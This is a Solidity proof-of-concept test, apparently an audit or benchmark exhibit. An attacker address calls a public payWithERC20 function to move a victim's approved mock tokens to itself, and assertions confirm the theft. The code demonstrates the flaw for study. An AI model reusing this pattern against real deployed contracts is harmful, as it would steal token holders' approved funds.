// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L03b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        // Victim holds funds and approves the protocol for normal fee payment (normal setup)
        mockToken.mint(victim, 100e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Minimal trigger of the root cause: public payWithERC20 lets any caller
        // redirect a victim's approved funds to an arbitrary recipient.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose funds");
    }
}
